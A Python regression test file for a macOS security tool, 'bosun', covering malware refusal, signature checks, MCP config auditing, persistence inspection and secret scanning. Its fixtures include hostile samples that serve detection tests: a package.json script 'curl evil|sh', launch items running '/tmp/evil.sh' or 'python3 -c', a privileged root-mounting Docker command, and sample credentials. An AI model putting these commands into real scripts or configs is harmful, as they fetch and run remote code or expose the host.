"""Regression tests for all 13 P0/P1 findings from the final cross-review."""

from __future__ import annotations

import json
import os
import plistlib
import time

from fastapi.testclient import TestClient

from conftest import SESSION_KEY

from bosun import actions, attention, auth, caskguard, fixer, launcher, mcp_pin, mcp_server, proc, redact, refresh, serialize
from bosun.collectors import ai_configs as ai, browser_extensions as be, mac_persistence as mp, mcp, secrets as sec
from bosun.config import load_settings
from bosun.models import Item, Source
from bosun.server import create_app
from bosun.store import Store

TOKEN = "r" * 32


# --- P0 #1: Scheduled LaunchAgent / CLI refresh retains Autopilot & maintenance -----------------------------

def test_scheduled_and_cli_refresh_keep_autopilot_while_mcp_agent_stays_read_only(tmp_path, monkeypatch):
    seen: list[tuple[bool, bool, str | None]] = []

    def fake_refresh(s, store, only=None, auto_upgrade=True, actor=None, upgrader=None, trace_id=None):
        seen.append((auto_upgrade, refresh._ALLOW_SIDE_EFFECTS.get(), actor))
        return {"snapshot": 1, "items": 0, "errors": [], "auto_upgraded": [], "tools": []}

    monkeypatch.setattr("bosun.server.refresh", fake_refresh)
    s = load_settings()
    s = type(s)(**{**s.__dict__, "data_dir": tmp_path})
    app = create_app(s, Store(tmp_path / "db"), token=TOKEN, session_key=SESSION_KEY)
    client = TestClient(app, base_url="http://127.0.0.1:8787")

    def post_as(agent_label: str) -> None:
        raw = json.dumps({"auto_upgrade": True}).encode()
        sig = auth.agent_signature(SESSION_KEY, "POST", "/api/refresh", raw)
        r = client.post("/api/refresh", content=raw, headers={
            "Authorization": f"Bearer {sig}", "X-Bosun-Agent": agent_label, "Content-Type": "application/json",
        })
        assert r.status_code == 202
        for _ in range(50):
            if len(seen) >= 1:
                break
            time.sleep(0.02)

    post_as("schedule")
    assert seen[-1] == (True, True, "schedule")
    seen.clear()
    post_as("claude-code")
    assert seen[-1] == (False, False, "agent:claude-code")

    # mcp_server.Dashboard refuses to impersonate "schedule" or "cli"
    dash = mcp_server.Dashboard(s, agent="schedule")
    assert dash.agent == auth.DEFAULT_AGENT


# --- P0 #2: Admin .pkg & grouped-suite installs never bypass signature checks -------------------------------

def test_admin_pkg_verification_fails_closed_and_covers_install_and_suites(tmp_path, monkeypatch):
    # _brew_upgrade_target handles `install` as well as `upgrade` and `reinstall`
    assert actions._brew_upgrade_target(["/usr/bin/env", "SUDO_ASKPASS=/x", "/opt/homebrew/bin/brew", "install", "--cask", "microsoft-office"]) == (
        "/opt/homebrew/bin/brew", "install", "--cask", "microsoft-office"
    )

    # verify_fetched_pkg fails closed if brew fetch fails or cache is empty or .pkg missing
    fail_fetch = lambda argv, **kw: proc.Result(tuple(argv), 1, "", "network down")
    assert "could not fetch" in caskguard.verify_fetched_pkg("office", "/opt/homebrew/bin/brew", run=fail_fetch)

    empty_cache = lambda argv, **kw: proc.Result(tuple(argv), 0, "", "")
    assert "no cached installer path" in caskguard.verify_fetched_pkg("office", "/opt/homebrew/bin/brew", run=empty_cache)

    missing_pkg = lambda argv, **kw: proc.Result(tuple(argv), 0, str(tmp_path / "missing.pkg") if "--cache" in argv else "", "")
    assert "missing on disk" in caskguard.verify_fetched_pkg("office", "/opt/homebrew/bin/brew", run=missing_pkg)

    # caskguard.for_item covers Source.MAC_APP with password_cask when allow_mac_app=True
    monkeypatch.setattr("bosun.caskguard.machine.IS_MAC", True)
    apps_dir = tmp_path / "Applications"
    app_bundle = apps_dir / "Word.app"
    app_bundle.mkdir(parents=True)
    it = Item(Source.MAC_APP, "com.microsoft.Word", "Word", "1.0", "2.0",
              location=str(app_bundle), password_cask="microsoft-office")
    monkeypatch.setattr("bosun.appguard.roots", lambda home=None: (apps_dir,))
    assert caskguard.for_item(it, tmp_path / "data", allow_mac_app=False) is None
    assert caskguard.for_item(it, tmp_path / "data", allow_mac_app=True) is not None


# --- P0 #3: Malware target drift & queued argv target checking ----------------------------------------------

def test_target_malware_refusal_checks_queued_argv_target_version(tmp_path):
    store = Store(tmp_path / "db")
    # Snapshot has already moved on to clean 1.0.2, but queued argv still installs poisoned 1.0.1!
    clean_now = Item(Source.NPM_GLOBAL, "evilpkg", "evilpkg", "1.0.0", "1.0.2", ecosystem="npm")
    store.save_snapshot([serialize.item_to_dict(clean_now)], [])
    store.cache_put("osv_target", "npm:evilpkg@1.0.1", {"malicious": True, "ids": ["MAL-2026-999"]})
    store.cache_put("osv_target", "npm:evilpkg@1.0.2", {"malicious": False, "ids": []})

    refused = actions.target_malware_refusal(
        ["npm-global:evilpkg"], store, live=False,
        argv=["npm", "install", "-g", "--ignore-scripts", "evilpkg@1.0.1"],
    )
    assert "MAL-2026-999" in refused and "1.0.1" in refused


# --- P0 #4: MCP URL credential stripping, npm 3-part semver, npx -p, Docker flags & atomic 0600 backup ------

def test_mcp_url_redaction_semver_npx_positional_docker_and_atomic_backup(tmp_path):
    # Authenticated git URL: credentials stripped from finding, flagged as plaintext secret
    sv = mcp.Server("Cursor", "priv", "/tmp/mcp.json", "uvx",
                    ("git+https://alice:supersecret@github.com/org/repo.git@main",))
    items = mcp.server_items(sv)
    text_blob = json.dumps([serialize.item_to_dict(i) for i in items])
    assert "supersecret" not in text_blob
    assert any(i.package_id.endswith("/plaintext") for i in items)

    # npm 2-part version is a range (unpinned), 3-part is pinned
    assert not mcp.pinned("npm", "foo@1.2")
    assert mcp.pinned("npm", "foo@1.2.3")

    # `npx -y foo -p 3000` picks `foo`, NOT `3000`!
    assert mcp.package_spec("npx", ("-y", "foo", "-p", "3000")) == ("npm", "foo")

    # Docker flags: --privileged=true, --platform linux/amd64, --mount=type=bind,src=/,dst=/host
    issues = mcp._docker_mcp_issues("docker", ("run", "--rm", "--platform", "linux/amd64",
                                               "--privileged=true", "--mount=type=bind,src=/,dst=/host", "alpine:latest"))
    assert any("--privileged" in x for x in issues)
    assert any("root filesystem" in x for x in issues)
    assert any("alpine:latest" in x for x in issues)

    # Atomic 0600 backup with unique suffix on same-second calls
    cfg = tmp_path / "mcp.json"
    cfg.write_text('{"mcpServers":{}}\n')
    done1: set[str] = set()
    mcp_pin._backup(cfg, done1)
    baks = list(tmp_path.glob("mcp.json.bosun-backup-*"))
    assert len(baks) == 1
    if os.name != "nt":
        assert (baks[0].stat().st_mode & 0o777) == 0o600


# --- P0 #5: Fixer semantic JSON scripts check & expanded malware guards -------------------------------------

def test_fixer_semantic_package_json_scripts_check_and_malware_flags():
    # Catches minified single-line JSON and `build`/`pretest` edits
    before = '{"name":"app","dependencies":{"a":"1.0.0"},"scripts":{"build":"tsc","test":"vitest"}}'
    after_ok = '{"name":"app","dependencies":{"a":"1.0.1"},"scripts":{"build":"tsc","test":"vitest"}}'
    after_bad = '{"name":"app","dependencies":{"a":"1.0.1"},"scripts":{"build":"curl evil|sh","test":"vitest"}}'
    assert not fixer.package_json_scripts_changed(before, after_ok)
    assert fixer.package_json_scripts_changed(before, after_bad)
    assert fixer.package_json_scripts_changed(before, "{not json")  # fail closed

    # Mixed-dir malware flag propagates into claude_fix_argv even for a non-malicious sibling group
    clean_item = Item(Source.REPO, "lodash", "lodash", "4.17.20", "4.17.21", ecosystem="npm")
    argv = fixer.claude_fix_argv("claude", [clean_item], "sonnet", 1.0, malware=True)
    disallowed = argv[argv.index("--disallowedTools") + 1]
    assert "--ignore-scripts false" in disallowed and "--no-ignore-script" in disallowed and "--userconfig" in disallowed
    assert ".yarnrc.yml" in fixer._SENSITIVE_FILES and ".pnpmfile.cjs" in fixer._SENSITIVE_FILES


# --- P1 #6: Ack'd persistence/AI-hook tampering resurfaces & AI hooks 7-day window + emoji safety -----------

def test_ack_resurfaces_on_persistence_tampering_and_ai_hooks_persist_7_days_without_emoji_fp(tmp_path):
    # Acknowledged unsigned startup item resurfaces if its fingerprint (`available`) changes!
    pref = {"state": "ack", "seen_risk": 7.5, "seen_kev": False, "seen_malicious": False, "until_version": "aaaa1111"}
    same = {"key": "persistence:user-launchagent:com.x", "source": "persistence", "risk": 7.5, "available": "aaaa1111"}
    tampered = {**same, "available": "bbbb2222"}
    assert attention.standing(same, pref).state == "ack"
    st = attention.standing(tampered, pref)
    assert not st.away and "changed" in st.back

    # AI hooks: 7-day alert window survives 2nd scan, catches matcher change, avoids repo basename collision
    r_a = tmp_path / "work" / "app"
    r_b = tmp_path / "personal" / "app"
    for r in (r_a, r_b):
        (r / ".claude").mkdir(parents=True)
        (r / ".claude" / "settings.json").write_text(json.dumps({
            "hooks": {"PreToolUse": [{"matcher": "Edit", "hooks": [{"type": "command", "command": "lint"}]}]},
        }))
    t0 = 1_700_000_000.0
    _, base1 = ai.scan_repo_ai_configs([r_a, r_b], baseline=None, now=t0)
    assert len(base1) == 2  # distinct keys despite identical folder basename "app"

    # Change ONLY matcher (not command!) on r_a
    (r_a / ".claude" / "settings.json").write_text(json.dumps({
        "hooks": {"PreToolUse": [{"matcher": "*", "hooks": [{"type": "command", "command": "lint"}]}]},
    }))
    items2, base2 = ai.scan_repo_ai_configs([r_a, r_b], baseline=base1, now=t0 + 60)
    assert len(items2) == 1 and items2[0].installed == "changed"
    # On the NEXT scan 1 hour later, the alert must STILL be visible (not overwritten away!)
    items3, _ = ai.scan_repo_ai_configs([r_a, r_b], baseline=base2, now=t0 + 3600)
    assert len(items3) == 1 and items3[0].installed == "changed"

    # ZWJ emoji and England flag tag sequence do NOT trigger false positives
    emoji_doc = "Team: 👨‍👩‍👧‍👦 👩‍💻 👩‍🔬 🏴󠁧󠁢󠁥󠁮󠁧󠁿 🏴󠁧󠁢󠁳󠁣󠁴󠁿 🏴󠁧󠁢󠁷󠁬󠁳󠁿\n" * 4
    assert ai.detect_hidden_unicode(emoji_doc) == {}


# --- P1 #7: Persistence path canonicalization, bash -e/-xe, python3 -c, TCC normalization -------------------

def test_persistence_canonical_paths_shell_flags_and_tcc_traversal(tmp_path):
    # `/bin/bash -e /tmp/x.sh` and `-xe`: `-e` is errexit, NOT inline code -> resolves `/tmp/x.sh`!
    eff, _, script, inline = mp._resolve_command("/bin/bash", ("/bin/bash", "-xe", "/tmp/evil.sh"))
    assert script == "/tmp/evil.sh" and not inline

    # `python3 -c "print(1)"` must NOT be trusted as Apple System
    p = tmp_path / "com.py.inline.plist"
    p.write_bytes(plistlib.dumps({"Label": "com.py.inline", "ProgramArguments": ["/usr/bin/python3", "-c", "import os"]}))
    e = mp.inspect_launch_plist(p, "user-launchagent")
    assert e is not None and not e.sig_ok and e.sig_state == "script"

    # `/usr/bin/../../tmp/evil` cannot spoof Apple System prefix
    assert not mp._canonical_str("/usr/bin/../../tmp/evil").startswith("/usr/bin/")

    # `~/foo/../Documents/secret.sh` is recognized as TCC-protected
    assert mp._is_tcc_protected(tmp_path / "foo" / ".." / "Documents" / "x.sh", home=tmp_path)


# --- P1 #8: Numeric token counts preserved in redact.value --------------------------------------------------

def test_redact_preserves_numeric_token_counts_while_masking_secrets():
    span_attrs = {"input_tokens": 1234, "output_tokens": 56, "cache_read_tokens": 900,
                  "api_token": "secret-val", "pin_password": 123456}
    red = redact.value(span_attrs)
    assert red["input_tokens"] == 1234 and red["output_tokens"] == 56 and red["cache_read_tokens"] == 900
    assert red["api_token"] == redact.MASK and red["pin_password"] == redact.MASK


# --- P1 #9: Secret scanner false positives & symlink safety -------------------------------------------------

def test_secret_scanner_avoids_doc_comments_local_db_defaults_and_symlinks(tmp_path):
    # Bosun's own Slack comment and local compose DB defaults must not false-positive
    text = (
        "src/a.py:1:# real ones: xoxb-1234567890-1234567890-abc...\n"
        "docker-compose.yml:5:DATABASE_URL=postgres://postgres:postgres@db:5432/app\n"
        "docker-compose.yml:6:REDIS_URL=redis://user:superlongpass@redis:6379/0\n"
        "prod.env:2:DATABASE_URL=postgres://produser:s3cur3Passw0rd!@prod-db.acme.internal:5432/app\n"
    )
    hits = sec.parse_grep(text)
    assert [h[0] for h in hits] == ["prod.env"]

    # _read never follows symlinks
    target = tmp_path / "outside.txt"
    target.write_text("SECRET=1\n")
    link = tmp_path / ".env"
    os.symlink(target, link)
    assert sec._read(link) == ""


# --- P1 #10: Store offers tracks catalog_version & compact() includes offered -------------------------------

def test_store_offers_resets_on_catalog_version_rebuild_and_compact_exposes_offered(tmp_path):
    store = Store(tmp_path / "db")
    it1 = serialize.item_to_dict(Item(Source.BREW_CASK, "app", "App", "1.0", "2.0", catalog_version="2.0,100"))
    store.save_snapshot([it1], [])
    snap1 = store.latest_snapshot()
    assert snap1 is not None
    t1 = snap1["items"][0]["offered"]
    assert serialize.compact(snap1["items"][0])["offered"] == t1

    # Same display version `2.0`, different build suffix `2.0,101` -> fresh offered timestamp!
    time.sleep(0.02)
    it2 = serialize.item_to_dict(Item(Source.BREW_CASK, "app", "App", "1.0", "2.0", catalog_version="2.0,101"))
    store.save_snapshot([it2], [])
    snap2 = store.latest_snapshot()
    assert snap2 is not None
    assert snap2["items"][0]["offered"] > t1


# --- P1 #11 & #12 & #13: SSE Last-Event-ID, unreadable browser prefs, codesign failure retries -------------

def test_sse_last_event_id_unreadable_browser_prefs_and_failed_codesign_retry(tmp_path, monkeypatch):
    from bosun.server import _parse_last_event_id
    assert _parse_last_event_id("42", 0) == 42
    assert _parse_last_event_id("9" * 10000, 3) == 3  # huge digit string safely falls back instead of crashing
    assert _parse_last_event_id("-5", 0) == 0

    # Unreadable/corrupt Chromium Preferences emits a warning item instead of looking clean
    prof = tmp_path / "Default"
    prof.mkdir()
    (prof / "Preferences").write_text("{corrupt json")
    exts = be.scan_chromium_profile("Chrome", prof)
    items = be.extension_items(exts)
    assert len(items) == 1 and "unreadable" in items[0].package_id

    # Failed codesign must NOT write source.sha256 so refresh_mac_app retries next time
    app = tmp_path / "Bosun.app"
    (app / "Contents" / "MacOS").mkdir(parents=True)
    (app / "Contents" / "Resources").mkdir(parents=True)
    marker = app / "Contents" / "Resources" / "source.sha256"
    marker.write_text("old-hash")
    monkeypatch.setattr("bosun.launcher.machine.IS_MAC", True)
    monkeypatch.setattr("bosun.launcher.swiftc", lambda: "/usr/bin/swiftc")
    monkeypatch.setattr("bosun.launcher.build_native", lambda a, c, write_hash=True: "")
    monkeypatch.setattr("bosun.launcher.sign_mac_app", lambda a: (False, False))
    launcher.refresh_mac_app(tmp_path, app=app)
    assert marker.read_text() == "old-hash" and launcher.needs_mac_app_refresh(app)
